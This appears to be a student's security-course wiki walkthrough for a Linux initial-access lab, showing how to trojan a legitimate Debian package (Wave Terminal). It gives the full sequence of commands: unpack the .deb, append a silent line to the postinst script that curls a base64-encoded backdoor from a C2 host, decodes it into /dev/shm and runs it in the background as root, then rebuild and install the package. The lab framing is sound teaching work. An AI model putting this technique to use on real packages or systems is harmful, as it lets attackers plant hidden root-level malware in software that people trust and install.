## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-10-%E2%80%90-Linux-Initial-Access)

# Why packages make good cover
Debian packages can carry maintainer scripts that dpkg runs at install time. The postinst script runs after the package files are unpacked, and dpkg -i runs it as root. A modified package therefore executes whatever you place in that script with full privileges on the machine where it is installed. Attackers hide inside legitimate software for exactly this reason. You will take a real application package, add a payload line to its postinst script, and install it on your own container.


Any .deb will do. This walkthrough uses Wave Terminal, waveterm-linux-amd64-0.14.5.deb, because it was the first .deb I found on my workstation while building the lab.

# Obtain a legitimate .deb
<img width="786" height="199" alt="image" src="https://github.com/user-attachments/assets/78fec168-b563-4e43-bb79-27e25f5751da" />

1. Download waveterm on champuser vm: 
<img width="627" height="216" alt="image" src="https://github.com/user-attachments/assets/3f887b0b-1a75-4b60-b5a1-664366710eae" />

# Unpack the package
dpkg-deb -R extracts a package into a plain directory tree with two parts. The DEBIAN/ directory holds the control files and maintainer scripts. Everything else (usr/, opt/, and so on) is the filesystem payload that installs onto the machine.

<img width="791" height="168" alt="image" src="https://github.com/user-attachments/assets/02546560-e213-4a50-910e-bc0bdfd8cee5" />

* Run the commands below: 
```
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5/
cd DEBIAN/
ls
```

<img width="629" height="274" alt="image" src="https://github.com/user-attachments/assets/51d7a70d-6c14-4781-b0b3-886cda8cf2cd" />

# Edit the postinst script
Open postinst in Your Text Editor of Choice and append your payload line at the end of the file. The script runs as root during installation, so the line inherits root. It also has to stay silent while it runs. The next section gives you the exact line and explains why each piece is shaped the way it is.

<img width="789" height="196" alt="image" src="https://github.com/user-attachments/assets/5624eab7-55f2-4090-be34-3199d5303ee9" />

* Run the command below: 
```
nano postinst

```


# Keep the payload silent
<img width="791" height="151" alt="image" src="https://github.com/user-attachments/assets/0290d024-bbf2-448b-a0da-74a6587fbfc1" />

On your C2 host, encode the payload from above so it traverses the network as text, then stage it like any other file. I staged the file as y.b on port 4000; use the name and port of your own staging server.

* Run the below commands: 
```
base64 backdoor > y.b
python3 -m http.server 4000
```
<img width="568" height="314" alt="image" src="https://github.com/user-attachments/assets/b7372382-e28f-493e-83e4-d044e6888911" />

* Then this is the line that goes into postinst.
```
curl --silent http://192.168.77.60:4000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 \ 
&
```

<img width="786" height="261" alt="image" src="https://github.com/user-attachments/assets/09f0cb95-b403-4978-81f8-ba386d4d1588" />

* Each piece does one job:
   * `curl --silent http://192.168.77.60:4000/y.b` pulls the base64-encoded payload from your staging server. 192.168.77.60 is your C2 host (your Kali VM), and the 2>/dev/null drops curl's errors.
   * `base64 -d > /dev/shm/runrun` decodes the stream straight into a file. The base64 wrapper keeps a raw binary from ever sitting in a staging directory, and its own errors are dropped too.
   * `/dev/shm` is a tmpfs filesystem. Files there live in memory and vanish on reboot.
   * `chmod +x /dev/shm/runrun` makes the dropped file executable.
   * `>/dev/null 2>&1` hides everything the payload prints. Order matters here: point stdout at /dev/null first, then send stderr to wherever stdout goes. The other way around leaves stderr attached to the terminal.
   * The trailing & backgrounds the entire command chain, so postinst finishes right away while the payload runs quietly behind the installer.

<img width="791" height="194" alt="image" src="https://github.com/user-attachments/assets/736f7926-4a1b-4ee0-8b8b-16f48ebdfd5b" />

# Back up the original package
From the parent directory, rename the untouched .deb. Rebuilding writes a new file under the original name, so the backup keeps a clean copy for comparison and reinstall.

<img width="789" height="171" alt="image" src="https://github.com/user-attachments/assets/f4fe4874-1fd9-47b8-b0c0-5031a340c233" />

* Run the command below: 
```
cd ../../
mv waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5.deb.bk
```

# Rebuild the package:
dpkg-deb -b packs the modified directory tree back into a .deb. The result carries your postinst changes and looks like the original package to anyone who installs it.

<img width="794" height="217" alt="image" src="https://github.com/user-attachments/assets/f1581387-ab96-4f19-b756-681f4a97f067" />

* Run the command below: 
```
dpkg-deb -b waveterm-linux-amd64-0.14.5
```

# Install and watch the callback
Install with dpkg -i. The postinst script runs as root, the payload line executes in the background, and the installer output stays clean. Your job is to confirm the session comes back to your C2 handler.

<img width="797" height="174" alt="image" src="https://github.com/user-attachments/assets/33adb30d-0c35-454a-b206-d6635592fd67" />

* Run the command below: 
```
sudo dpkg -i waveterm-linux-amd64-0.14.5.deb
```

If nothing comes back, check the silent line first. A wrong URL or port fails quietly by design, so run the curl part by hand from the container before you blame the handler.

# Clean up
When the test is done, remove the payload from memory-backed storage. This is one command, and it is part of the job.

<img width="793" height="171" alt="image" src="https://github.com/user-attachments/assets/6fcc7afd-88f3-48a1-8359-36fbe39b4571" />

* Run the command below: 
```
sudo rm /dev/shm/runrun
```

# Submission: 
<img width="791" height="109" alt="image" src="https://github.com/user-attachments/assets/91a3dbfd-a767-48c3-922c-80cae4a575d1" />


Now we can unpack our .deb file
dpkg-deb -R extracts a package into a plain directory tree with two parts. The DEBIAN/ directory holds the control files and maintainer scripts. Everything else (usr/, opt/, and so on) is the filesystem payload that installs onto the machine.


https://github.com/user-attachments/assets/1ba5bc5f-d3ce-4318-8b82-579945f3a319


